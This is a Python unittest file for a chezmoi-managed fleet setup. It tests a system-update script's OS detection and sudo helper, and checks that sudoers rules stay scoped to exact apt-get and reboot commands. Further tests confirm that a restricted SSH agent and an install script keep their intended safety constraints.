class InstallScriptNoHardcodedMasters(unittest.TestCase):
    """Regression guard: a history purge once replaced the master names with a marker."""

    MARKER = "REDACTED" + "-HOST"

    def test_install_script_has_no_purge_marker(self):
        self.assertNotIn(self.MARKER, INSTALL_TMPL.read_text())

    def test_install_script_reads_masters_from_the_vault(self):
        text = INSTALL_TMPL.read_text()
        self.assertIn("${OP_ITEM}/masters", text)
        self.assertNotRegex(text, r'(?m)^MASTERS="[^"]+"')

    def test_no_purge_marker_in_the_fleet_agent_install_path(self):
        # Scoped guard: other known sites are tracked as follow-ups in the PR.
        for rel in (".chezmoiscripts/03-configure/run_after_install-fleet-agent.sh.tmpl",
                    "dot_local/share/fleet/agent/fleet-agent.sh"):
            self.assertNotIn(self.MARKER, (ROOT / rel).read_text(), rel)


def sysup_function(name):
    """Source text of one shell function of sysup (running the whole script would update this machine)."""
    m = re.search(r"^%s\(\) \{\n.*?^\}\n" % re.escape(name), SYSUP.read_text(), re.M | re.S)
    assert m, name
    return m.group(0)


@unittest.skipUnless(LINUX, "sysup helpers are exercised on Linux")
class SysupHelpers(unittest.TestCase):
    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="sysup-test-"))
        self.addCleanup(shutil.rmtree, self.root, True)
        self.bin = self.root / "bin"
        self.bin.mkdir()
        sudo = self.bin / "sudo"
        sudo.write_text('#!/usr/bin/env bash\necho "$*" >> "$STUB_DIR/sudo.log"\nexit "${STUB_SUDO_RC:-0}"\n')
        sudo.chmod(0o755)

    def profile(self, os_release, ostree=False, preset=None):
        rel = self.root / "os-release"
        rel.write_text(os_release)
        flag = self.root / "ostree-booted"
        if ostree:
            flag.write_text("")
        env = {"PATH": os.environ["PATH"], "SYSUP_OS_RELEASE": str(rel), "SYSUP_OSTREE_FLAG": str(flag),
               "OSTYPE": "linux-gnu"}
        if preset:
            env["MACHINE_PROFILE"] = preset
        script = "OSTYPE=linux-gnu\n" + sysup_function("_sysup_detect_profile") + '_sysup_detect_profile; printf %s "${MACHINE_PROFILE:-}"\n'
        out = subprocess.run(["bash", "-c", script], env=env, capture_output=True, text=True, timeout=20)
        self.assertEqual(out.returncode, 0, out.stderr)
        return out.stdout

    def test_ostree_flag_wins_over_os_release(self):
        self.assertEqual(self.profile('ID=fedora\nVARIANT_ID=silverblue\n', ostree=True), "fedora-atomic")
        self.assertEqual(self.profile('ID=debian\n', ostree=True), "fedora-atomic")

    def test_regular_fedora_is_not_atomic(self):
        self.assertEqual(self.profile('ID=fedora\n'), "fedora-server")

    def test_id_like_matched_as_whole_words(self):
        self.assertEqual(self.profile('ID=arch\n'), "arch-server")
        self.assertEqual(self.profile('ID=endeavouros\nID_LIKE=arch\n'), "arch-server")
        self.assertEqual(self.profile('ID=raspbian\nID_LIKE=debian\n'), "debian")
        self.assertEqual(self.profile('ID=pop\nID_LIKE="ubuntu debian"\n'), "debian")
        self.assertEqual(self.profile('ID=rocky\nID_LIKE="rhel centos fedora"\n'), "fedora-server")

    def test_substring_of_a_word_does_not_match(self):
        # "*arch*" used to match "monarch", "*fedora*" "fedorable"...
        self.assertEqual(self.profile('ID=monarchos\n'), "")
        self.assertEqual(self.profile('ID=searchlinux\nID_LIKE=searchy\n'), "")
        self.assertEqual(self.profile('ID=fedorable\n'), "")

    def test_preset_machine_profile_is_kept(self):
        self.assertEqual(self.profile('ID=debian\n', preset="omarchy"), "omarchy")

    def run_sudo_helper(self, tty):
        script = sysup_function("_sysup_sudo") + '_sysup_sudo apt-get update; echo "rc=$?"\n'
        env = {"PATH": f"{self.bin}:{os.environ['PATH']}", "STUB_DIR": str(self.root)}
        if tty:
            import pty
            master, slave = pty.openpty()
            self.addCleanup(os.close, master)
            self.addCleanup(os.close, slave)
            stdin = slave
        else:
            stdin = subprocess.DEVNULL
        out = subprocess.run(["bash", "-c", script], env=env, stdin=stdin, capture_output=True, text=True, timeout=20)
        log = (self.root / "sudo.log").read_text().strip()
        return log, out

    def test_sudo_is_non_blocking_without_a_tty(self):
        log, _ = self.run_sudo_helper(tty=False)
        self.assertEqual(log, "-n apt-get update")

    def test_sudo_keeps_prompting_with_a_tty(self):
        log, _ = self.run_sudo_helper(tty=True)
        self.assertEqual(log, "apt-get update")

    def test_sudo_failure_without_tty_gives_a_clear_message(self):
        script = sysup_function("_sysup_sudo") + '_sysup_sudo apt-get update; echo "rc=$?"\n'
        env = {"PATH": f"{self.bin}:{os.environ['PATH']}", "STUB_DIR": str(self.root), "STUB_SUDO_RC": "1"}
        out = subprocess.run(["bash", "-c", script], env=env, stdin=subprocess.DEVNULL, capture_output=True,
                             text=True, timeout=20)
        self.assertIn("rc=1", out.stdout)
        self.assertIn("sudoers", out.stderr)
        self.assertIn("/etc/sudoers.d/sysup", out.stderr)

    def test_no_bare_sudo_left_in_sysup(self):
        code = "\n".join(ln for ln in SYSUP.read_text().splitlines() if not ln.lstrip().startswith("#"))
        helper = sysup_function("_sysup_sudo")
        rest = code.replace(helper, "")
        self.assertNotRegex(rest, r"(^|[\s;&|(])sudo\s")


def render_sudoers_rule(user="fleetuser"):
    """Heredoc of the sudoers template, expanded by bash exactly like the real script does."""
    text = SUDOERS_TMPL.read_text().replace("{{ .chezmoi.username }}", user)
    m = re.search(r'cat > "\$TMP" <<EOF\n(.*?)\nEOF\n', text, re.S)
    assert m, "heredoc not found"
    script = 'RULE_USER="%s"\ncat <<EOF\n%s\nEOF\n' % (user, m.group(1))
    out = subprocess.run(["bash", "-c", script], capture_output=True, text=True, timeout=20)
    assert out.returncode == 0, out.stderr
    return out.stdout


class SudoersRule(unittest.TestCase):
    def test_env_keep_is_scoped_to_apt_get_only(self):
        rule = render_sudoers_rule()
        keeps = [ln for ln in rule.splitlines() if "env_keep" in ln and not ln.lstrip().startswith("#")]
        self.assertEqual(keeps, ['Defaults!/usr/bin/apt-get env_keep += "DEBIAN_FRONTEND NEEDRESTART_MODE"'])
        # The scoped Defaults targets the very path the NOPASSWD apt-get rules use.
        self.assertIn("NOPASSWD: /usr/bin/apt-get update", rule)

    def test_header_does_not_cite_a_nonexistent_script_name(self):
        text = SUDOERS_TMPL.read_text()
        self.assertNotIn("run_onchange_install-sudoers-sysup", text)
        self.assertIn("run_always_install-sudoers-sysup", text)

    @unittest.skipUnless(shutil.which("visudo"), "visudo not available")
    def test_rendered_rule_passes_visudo(self):
        rule = render_sudoers_rule()
        tmp = Path(tempfile.mkdtemp(prefix="sudoers-test-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        f = tmp / "sysup"
        f.write_text(rule)
        f.chmod(0o440)
        out = subprocess.run([shutil.which("visudo"), "-cf", str(f)], capture_output=True, text=True, timeout=20)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)


class StaticContracts(unittest.TestCase):
    """Source-level invariants (INVARIANTS.md) that no behaviour test would notice."""

    def test_verbs_list_is_exact_and_ping_is_not_a_case(self):
        text = AGENT.read_text()
        for verb in VERBS:
            self.assertIn(verb, text)
        self.assertNotRegex(text, re.compile(r"^\s*'?ping'?\)", re.I | re.M))
        cases = re.findall(r"^\s*((?:check|update|reboot-status|reboot|report|packages)(?:\|[a-z-]+)*)\)", text, re.M)
        allowed = [c for c in cases if "|" in c][0].split("|")
        self.assertEqual(sorted(allowed), sorted(VERBS))

    def test_agent_has_no_free_form_eval_of_the_ssh_command(self):
        text = AGENT.read_text()
        self.assertNotRegex(text, r"eval\s+[\"']?\$\{?SSH_ORIGINAL_COMMAND")
        self.assertNotRegex(text, r"(bash|sh)\s+-c\s+[\"']?\$\{?SSH_ORIGINAL_COMMAND")

    def test_bash32_pitfalls_absent(self):
        for path in (AGENT, SYSUP):
            text = "\n".join(
                line for line in path.read_text().splitlines() if not line.lstrip().startswith("#")
            )
            self.assertNotIn("declare -A", text, path)
            self.assertNotIn("mapfile", text, path)
            self.assertNotIn("readarray", text, path)
            self.assertIsNone(re.search(r"\$\{[A-Za-z_]+(,,|\^\^)\}", text), path)

    def test_sudoers_adds_only_the_exact_reboot_command(self):
        text = SUDOERS_TMPL.read_text()
        reboot_rules = re.findall(r"NOPASSWD: (/\S*systemctl\S*.*)", text)
        self.assertEqual(reboot_rules, ["/usr/bin/systemctl reboot"])
        rules = re.findall(r"NOPASSWD: (.*)", text)
        for rule in rules:
            self.assertNotRegex(rule, r"[*?]|ALL\b", rule)
            self.assertNotIn("systemd-run", rule)
        self.assertNotRegex(text, r"NOPASSWD:\s*ALL")

    def test_sysup_is_non_interactive_and_matches_sudoers(self):
        # Static on purpose: running sysup for real would update this machine.
        sysup = SYSUP.read_text()
        self.assertIn("export DEBIAN_FRONTEND=noninteractive", sysup)
        self.assertIn("export NEEDRESTART_MODE=l", sysup)
        apt = "apt-get dist-upgrade -y -o Dpkg::Options::=--force-confdef -o Dpkg::Options::=--force-confold"
        self.assertIn(apt, sysup)
        sudoers = SUDOERS_TMPL.read_text().replace("\\", "")
        self.assertIn("/usr/bin/" + apt, sudoers, "sudoers must allow exactly the command sysup runs")
        self.assertIn('env_keep += "DEBIAN_FRONTEND NEEDRESTART_MODE"', sudoers)

    def test_agent_never_passes_reboot_to_sysup(self):
        agent = "\n".join(
            ln for ln in AGENT.read_text().splitlines() if not ln.lstrip().startswith("#")
        )
        self.assertNotIn("--reboot", agent)

    def test_shell_functions_only_call_the_script(self):
        aliases = (ROOT / "dot_shell_common/aliases.sh").read_text()
        self.assertIn('command sysup "$@"', aliases)
        fish = (ROOT / "dot_config/private_fish/config.fish.tmpl").read_text()
        self.assertIn("command sysup $argv", fish)
        nu = (ROOT / "dot_config/nushell/config.nu").read_text()
        self.assertIn("^sysup ...$rest", nu)
        for text in (aliases, fish, nu):
            self.assertNotIn("apt-get dist-upgrade", text)
            self.assertNotIn("dnf upgrade", text)

    def test_install_template_forces_the_agent_command(self):
        if not INSTALL_TMPL.exists():
            self.skipTest("install template not present")
        text = INSTALL_TMPL.read_text()
        self.assertIn('restrict,command="/usr/local/libexec/fleet-agent"', text)
        self.assertIn("install -o root -g root -m 0755", text)


class InstallScriptStatic(unittest.TestCase):
    """Source-level contract of the install script (no chezmoi, no execution)."""

    def setUp(self):
        self.text = INSTALL_TMPL.read_text()
        self.body = self.text.split("set -uo pipefail", 1)[1]
        self.code = "\n".join(ln for ln in self.body.splitlines() if not ln.lstrip().startswith("#"))

    def test_file_is_run_after(self):
        # run_after_: every apply, after the targets (secret-read config written).
        self.assertTrue(INSTALL_TMPL.name.startswith("run_after_"))

    def test_every_exit_is_exit_0(self):
        exits = re.findall(r"\bexit\b(?:\s+(\S+))?", self.code.replace("exit !found", ""))
        self.assertTrue(exits)
        self.assertEqual(set(exits), {"0"})

    def test_secret_read_is_time_bounded(self):
        self.assertIn("command -v timeout", self.code)
        self.assertIn("timeout 20 python3", self.code)

    def test_no_new_sudo_rules(self):
        self.assertNotIn("NOPASSWD", self.text)
        self.assertNotIn("sudoers", self.code)


if __name__ == "__main__":
    unittest.main()
